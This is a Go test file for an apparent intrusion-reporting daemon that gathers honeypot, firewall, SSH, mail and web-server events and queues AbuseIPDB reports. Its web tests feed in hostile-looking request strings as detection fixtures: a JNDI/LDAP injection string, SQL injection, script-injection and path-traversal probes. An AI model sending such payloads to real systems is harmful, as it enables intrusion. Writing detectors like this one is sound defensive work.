package app

import (
	"context"
	"fmt"
	"io"
	"log/slog"
	"net/netip"
	"path/filepath"
	"testing"
	"time"

	"github.com/moyaicloud/sneechbot/internal/config"
	"github.com/moyaicloud/sneechbot/internal/event"
	"github.com/moyaicloud/sneechbot/internal/sources"
	"github.com/moyaicloud/sneechbot/internal/store"
)

func TestOwnAddrsSkipsLoopbackAndLinkLocal(t *testing.T) {
	for _, s := range OwnAddrs() {
		ip, err := netip.ParseAddr(s)
		if err != nil {
			t.Fatalf("not an address: %q", s)
		}
		if ip.IsLoopback() || ip.IsLinkLocalUnicast() {
			t.Errorf("OwnAddrs returned %s", s)
		}
	}
}

func newTestApp(t *testing.T) *App {
	t.Helper()
	cfg := config.Default()
	cfg.AbuseIPDB.DryRun = true
	cfg.Storage.Path = filepath.Join(t.TempDir(), "t.db")
	return appWith(t, cfg)
}

// appWith starts an app with the given config, for example a second one on
// the same database, like after a restart.
func appWith(t *testing.T, cfg *config.Config) *App {
	t.Helper()
	if err := cfg.Validate(); err != nil {
		t.Fatal(err)
	}
	a, err := New(cfg, slog.New(slog.NewTextHandler(io.Discard, nil)), "test")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { a.Close() })
	return a
}

func pendingIPs(t *testing.T, a *App) map[string][]int {
	t.Helper()
	// Every queued report, however long it still waits for quiet.
	due, err := a.Store.DuePending(context.Background(), time.Now().Add(48*time.Hour), 100)
	if err != nil {
		t.Fatal(err)
	}
	out := map[string][]int{}
	for _, r := range due {
		out[r.IP] = r.Categories
	}
	return out
}

func TestReplayHoneypotSurvivesRestart(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	hit := func(ip string, ago time.Duration, port int, kind string) event.Event {
		return event.Event{Time: now.Add(-ago), IP: netip.MustParseAddr(ip), Source: event.SourceHoneypot,
			Kind: kind, Rule: event.RuleHoneypot, Port: port}
	}
	evs := []event.Event{
		hit("45.135.232.10", 5*time.Hour, 2222, event.KindConnect), // A: two ports
		hit("45.135.232.10", 3*time.Hour, 5555, event.KindProbe),
		hit("45.135.232.11", 2*time.Hour, 2222, event.KindConnect),  // B: one hit
		hit("45.135.232.12", 30*time.Hour, 2222, event.KindConnect), // C: outside the window
		hit("45.135.232.13", 4*time.Hour, 2222, event.KindConnect),  // D: two ports, already reported
		hit("45.135.232.13", 4*time.Hour, 2323, event.KindConnect),
		hit("45.135.232.14", time.Hour, 9999, event.KindConnect), // E: port no longer a decoy
		hit("45.135.232.14", time.Hour, 2222, event.KindConnect),
	}
	if err := a.Store.InsertEvents(ctx, evs); err != nil {
		t.Fatal(err)
	}
	if _, err := a.Store.UpsertPending(ctx, "45.135.232.13", []int{14, 22, 23}, "honeypot", now, now); err != nil {
		t.Fatal(err)
	}
	for ip := range pendingIPs(t, a) {
		due, _ := a.Store.DuePending(ctx, now.Add(time.Hour), 10)
		for _, r := range due {
			if r.IP == ip {
				_ = a.Store.FinishReport(ctx, r.ID, store.Finish{Status: store.StatusDryRun, SentAt: now.Add(-time.Hour)})
			}
		}
	}

	if err := a.Replay(ctx); err != nil {
		t.Fatal(err)
	}
	got := pendingIPs(t, a)
	if len(got) != 1 || got["45.135.232.10"] == nil {
		t.Fatalf("pending after replay = %v, want only 45.135.232.10", got)
	}
	if cats := got["45.135.232.10"]; len(cats) != 3 { // 14, 22, 23 from ports 2222 and 5555
		t.Fatalf("categories = %v", cats)
	}

	// B's one hit before the restart still counts: a second port now fires.
	a.HandleBatch(ctx, []event.Event{hit("45.135.232.11", 0, 2323, event.KindConnect)})
	if _, ok := pendingIPs(t, a)["45.135.232.11"]; !ok {
		t.Fatal("B was not reported after its second port")
	}
	// C's old hit is outside the window, so one new hit is not enough.
	a.HandleBatch(ctx, []event.Event{hit("45.135.232.12", 0, 2323, event.KindConnect)})
	if _, ok := pendingIPs(t, a)["45.135.232.12"]; ok {
		t.Fatal("C was reported on a single hit in the window")
	}
}

// AbuseIPDB accepts only completed TCP connections. A blocked packet never
// became one (and its sender can be forged), so firewall events are kept for
// the dashboard and nothing else: no number of blocked ports reports an
// address, neither live nor after a restart.
func TestFirewallNeverReports(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	ip := netip.MustParseAddr("45.135.232.20")
	var evs []event.Event
	for i := 0; i < 40; i++ {
		evs = append(evs, event.Event{Time: now.Add(-time.Duration(40-i) * time.Minute), IP: ip, Source: event.SourceUFW,
			Kind: event.KindBlocked, Port: 1000 + i, Detail: "TCP", Categories: []int{14}})
	}
	a.HandleBatch(ctx, evs)
	if got := pendingIPs(t, a); len(got) != 0 {
		t.Fatalf("blocked connections queued a report: %v", got)
	}
	if stored, err := a.Store.EventsForIP(ctx, ip.String(), now.Add(-time.Hour), 100); err != nil || len(stored) != 40 {
		t.Fatalf("stored %d firewall events, want 40 (%v)", len(stored), err)
	}
	if err := a.Replay(ctx); err != nil {
		t.Fatal(err)
	}
	if got := pendingIPs(t, a); len(got) != 0 {
		t.Fatalf("blocked connections queued a report after a restart: %v", got)
	}
}

// Mistyping your own password a few times queues a report; logging in then
// cancels it and trusts the address, so later failures are ignored.
func TestSuccessfulLoginTrustsAddress(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	home := netip.MustParseAddr("45.135.232.30")
	fail := func(at time.Duration) event.Event {
		return event.Event{Time: now.Add(at), IP: home, Source: event.SourceSSH, Kind: event.KindAuthFail,
			Rule: event.RuleSSHAuth, Categories: []int{18, 22}}
	}
	var evs []event.Event
	for i := 0; i < 5; i++ {
		evs = append(evs, fail(time.Duration(i)*time.Second))
	}
	a.HandleBatch(ctx, evs)
	if _, ok := pendingIPs(t, a)[home.String()]; !ok {
		t.Fatal("5 failures did not queue a report")
	}
	a.HandleBatch(ctx, []event.Event{{Time: now.Add(10 * time.Second), IP: home, Source: event.SourceSSH, Kind: event.KindLoginOK}})
	if _, ok := pendingIPs(t, a)[home.String()]; ok {
		t.Fatal("the report survived a successful login")
	}
	reps, _ := a.Store.ReportsForIP(ctx, home.String())
	if len(reps) != 1 || reps[0].Status != store.StatusCancelled {
		t.Fatalf("report = %+v", reps)
	}
	e, _ := a.Store.AllowlistGet(ctx, home.String(), now)
	if e == nil || e.Reason != "login:ssh" || e.ExpiresAt.Before(now.Add(29*24*time.Hour)) {
		t.Fatalf("allowlist entry = %+v", e)
	}
	// Later failures from the trusted address are ignored entirely.
	var later []event.Event
	for i := 0; i < 10; i++ {
		later = append(later, fail(time.Minute+time.Duration(i)*time.Second))
	}
	a.HandleBatch(ctx, later)
	if _, ok := pendingIPs(t, a)[home.String()]; ok {
		t.Fatal("a trusted address was queued again")
	}
	// The trust survives a restart: a fresh App loads it from the database.
	a2, err := New(a.Cfg, a.Log, "test")
	if err != nil {
		t.Fatal(err)
	}
	defer a2.Close()
	if !a2.allow.allowed(home, now) {
		t.Fatal("trust lost on restart")
	}
}

func TestLoginTrustCanBeTurnedOff(t *testing.T) {
	a := newTestApp(t)
	a.Cfg.Trust.SuccessfulLogins = false
	ctx := context.Background()
	ip := netip.MustParseAddr("45.135.232.31")
	a.HandleBatch(ctx, []event.Event{{Time: time.Now(), IP: ip, Source: event.SourceSSH, Kind: event.KindLoginOK}})
	if e, _ := a.Store.AllowlistGet(ctx, ip.String(), time.Now()); e != nil {
		t.Fatalf("trusted with trust.successful_logins off: %+v", e)
	}
}

func TestDashboardActions(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	ip := netip.MustParseAddr("45.135.232.40")
	burst := func(from time.Duration) {
		var evs []event.Event
		for i := 0; i < 5; i++ {
			evs = append(evs, event.Event{Time: now.Add(from + time.Duration(i)*time.Second), IP: ip, Source: event.SourceSSH,
				Kind: event.KindAuthFail, Rule: event.RuleSSHAuth, Categories: []int{18, 22}})
		}
		a.HandleBatch(ctx, evs)
	}
	reportID := func() int64 {
		t.Helper()
		reps, _ := a.Store.ReportsForIP(ctx, ip.String())
		for _, r := range reps {
			if r.Status == store.StatusPending {
				return r.ID
			}
		}
		return 0
	}

	// Send now: goes out at once, despite the 6-hour quiet period.
	burst(0)
	ok, err := a.SendNow(ctx, reportID())
	if err != nil || !ok {
		t.Fatalf("send now: %v %v", ok, err)
	}
	if err := a.Reporter.ProcessDue(ctx); err != nil {
		t.Fatal(err)
	}
	if reps, _ := a.Store.ReportsForIP(ctx, ip.String()); reps[0].Status != store.StatusDryRun {
		t.Fatalf("not sent at once: %+v", reps[0])
	}

	// Cancel: the report is cancelled and the counts start again.
	other := netip.MustParseAddr("45.135.232.41")
	ip = other
	a.Cfg.AbuseIPDB.ReportCooldown = config.Duration(15 * time.Minute)
	burst(time.Minute)
	if ok, err := a.Cancel(ctx, reportID()); err != nil || !ok {
		t.Fatalf("cancel: %v %v", ok, err)
	}
	if reportID() != 0 {
		t.Fatal("report still queued after cancel")
	}
	burst(2 * time.Minute) // a new attack is counted from zero, and queued again
	if reportID() == 0 {
		t.Fatal("a new attack after cancel was not queued")
	}

	// Ignore: queued report cancelled, events ignored; unignore: counted again.
	if err := a.Ignore(ctx, ip, "my office"); err != nil {
		t.Fatal(err)
	}
	if reportID() != 0 {
		t.Fatal("ignore did not cancel the queued report")
	}
	burst(3 * time.Minute)
	if reportID() != 0 {
		t.Fatal("an ignored address was queued")
	}
	if err := a.Unignore(ctx, ip); err != nil {
		t.Fatal(err)
	}
	burst(4 * time.Minute)
	if reportID() == 0 {
		t.Fatal("not counted again after unignore")
	}
}

func TestWebRules(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	probe := func(ip string, at time.Duration, path string) event.Event {
		return event.Event{Time: now.Add(at), IP: netip.MustParseAddr(ip), Source: event.SourceWeb, Kind: event.KindProbe,
			Rule: event.RuleWeb, Key: path, Detail: "GET " + path + " HTTP/1.1", Categories: []int{19, 21}}
	}
	// The same path again and again is not a scan; three different ones are.
	var evs []event.Event
	for i := 0; i < 5; i++ {
		evs = append(evs, probe("45.135.232.60", time.Duration(i)*time.Second, "/.env"))
	}
	evs = append(evs, probe("45.135.232.61", 0, "/.env"), probe("45.135.232.61", time.Second, "/.git/config"))
	a.HandleBatch(ctx, evs)
	if got := pendingIPs(t, a); len(got) != 0 {
		t.Fatalf("queued too early: %v", got)
	}
	a.HandleBatch(ctx, []event.Event{probe("45.135.232.61", 2*time.Second, "/wp-login.php")})
	// One exploit attempt counts on its own.
	a.HandleBatch(ctx, []event.Event{{Time: now, IP: netip.MustParseAddr("45.135.232.62"), Source: event.SourceWeb,
		Kind: event.KindExploit, Rule: event.RuleWeb, Detail: "GET /?x=${jndi:ldap://a/b} HTTP/1.1", Categories: []int{21}}})
	got := pendingIPs(t, a)
	if len(got) != 2 || got["45.135.232.61"] == nil || got["45.135.232.62"] == nil {
		t.Fatalf("pending = %v", got)
	}
}

// webLine sends one access log line through the source's parser.
func webLine(t *testing.T, a *App, ip string, at time.Time, target string, status int) {
	t.Helper()
	line := fmt.Sprintf(`%s - - [05/Dec/2026:10:00:00 +0000] "GET %s HTTP/1.1" %d 153 "-" "Mozilla/5.0"`, ip, target, status)
	if p, ok := sources.ParseAccessLine(line, &a.Cfg.Sources.Webserver); ok {
		p.Event.Time = at
		a.Handle(context.Background(), p.Event)
	}
}

// Visitors who search for odd things, follow old links or read a page about
// attacks are never reported. Someone who tests for holes is.
func TestWebVisitors(t *testing.T) {
	a := newTestApp(t)
	now := time.Now()
	const visitor, tester, repeater = "45.135.232.63", "45.135.232.64", "45.135.232.65"
	for i, target := range []string{"/search?q=union+select+example", "/?s=/etc/passwd", "/?s=what+is+/etc/passwd", "/download?file=../a.pdf",
		"/matomo.php?action_name=What+is+/etc/passwd%3F&rand=1", "/blog/../old.css", "/images/missing.png", "/old/page.html",
		"/wp-login.php", "/wp-admin/", "/xmlrpc.php", "/cgi-bin/a.pl", "/cgi-bin/b.pl", "/backup-service.html"} {
		webLine(t, a, visitor, now.Add(time.Duration(i)*time.Second), target, 404)
	}
	for i := range 20 { // reloads a page whose title is a payload
		webLine(t, a, repeater, now, fmt.Sprintf("/matomo.php?action_name=<script>alert(1)</script>+explained&rand=%d", i), 200)
	}
	if got := pendingIPs(t, a); len(got) != 0 {
		t.Fatalf("visitors were queued: %v", got)
	}
	for i, target := range []string{"/?a=\"><script>alert(1)</script>", "/?a='+or+1=1", "/?b=\"><script>alert(1)</script>"} {
		webLine(t, a, tester, now.Add(time.Duration(i)*time.Second), target, 200)
	}
	if got := pendingIPs(t, a); len(got) != 1 || got[tester] == nil {
		t.Fatalf("pending = %v, want only %s", got, tester)
	}
}

// Requests an older version took for exploit attempts are judged again after
// the update, whether they are only stored or already queued for a report.
func TestOldFalseHitsAreDropped(t *testing.T) {
	a := newTestApp(t)
	a.Cfg.Sources.Webserver.Enabled = true
	ctx := context.Background()
	now := time.Now()
	const visitor, attacker = "45.135.232.66", "45.135.232.67"
	stored := func(ip, kind, detail string) {
		ev := event.Event{Time: now.Add(-time.Hour), IP: netip.MustParseAddr(ip), Source: event.SourceWeb, Kind: kind, Detail: detail}
		if err := a.Store.InsertEvents(ctx, []event.Event{ev}); err != nil {
			t.Fatal(err)
		}
	}
	stored(visitor, event.KindExploit, `GET /search?q=union+select+example HTTP/1.1`)
	stored(visitor, event.KindExploit, `GET /?s=\"><script>alert(1)</script> HTTP/1.1`)
	stored(attacker, event.KindExploit, `GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1`)
	if err := a.Replay(ctx); err != nil {
		t.Fatal(err)
	}
	if got := pendingIPs(t, a); len(got) != 1 || got[attacker] == nil {
		t.Fatalf("pending = %v, want only %s", got, attacker)
	}
	// The older version had queued the visitor.
	if _, err := a.Store.UpsertPending(ctx, visitor, []int{21}, event.SourceWeb, now.Add(-time.Hour), now); err != nil {
		t.Fatal(err)
	}
	a.Now = func() time.Time { return now.Add(7 * time.Hour) }
	if err := a.Reporter.ProcessDue(ctx); err != nil {
		t.Fatal(err)
	}
	for ip, want := range map[string]string{visitor: store.StatusCancelled, attacker: store.StatusDryRun} {
		if reps, err := a.Store.ReportsForIP(ctx, ip); err != nil || len(reps) != 1 || reps[0].Status != want {
			t.Errorf("%s: %+v %v, want %s", ip, reps, err, want)
		}
	}
}

// A mail user who mistypes their password and then logs in is trusted,
// exactly like SSH.
func TestMailLoginTrusts(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	ip := netip.MustParseAddr("45.135.232.90")
	var evs []event.Event
	for i := 0; i < 5; i++ {
		evs = append(evs, event.Event{Time: now.Add(time.Duration(i) * time.Second), IP: ip, Source: event.SourceMail,
			Kind: event.KindAuthFail, Rule: event.RuleMail, Detail: "imap", Categories: []int{18}})
	}
	a.HandleBatch(ctx, evs)
	if _, ok := pendingIPs(t, a)[ip.String()]; !ok {
		t.Fatal("5 failed mail logins were not queued")
	}
	a.HandleBatch(ctx, []event.Event{{Time: now.Add(time.Minute), IP: ip, Source: event.SourceMail, Kind: event.KindLoginOK, Detail: "imap"}})
	if _, ok := pendingIPs(t, a)[ip.String()]; ok {
		t.Fatal("report kept after a successful mail login")
	}
	if e, _ := a.Store.AllowlistGet(ctx, ip.String(), now); e == nil || e.Reason != "login:mail" {
		t.Fatalf("allowlist = %+v", e)
	}
}

// Failures and the successful login in one batch, as when a log is read in
// one go: the address is trusted and nothing is queued.
func TestLoginInSameBatchAsFailures(t *testing.T) {
	a := newTestApp(t)
	ctx := context.Background()
	now := time.Now()
	ip := netip.MustParseAddr("45.135.232.91")
	var evs []event.Event
	for i := 0; i < 5; i++ {
		evs = append(evs, event.Event{Time: now.Add(time.Duration(i) * time.Second), IP: ip, Source: event.SourceMail,
			Kind: event.KindAuthFail, Rule: event.RuleMail, Detail: "imap", Categories: []int{18}})
	}
	evs = append(evs, event.Event{Time: now.Add(10 * time.Second), IP: ip, Source: event.SourceMail, Kind: event.KindLoginOK})
	a.HandleBatch(ctx, evs)
	if _, ok := pendingIPs(t, a)[ip.String()]; ok {
		t.Fatal("reported although it logged in successfully in the same batch")
	}
}
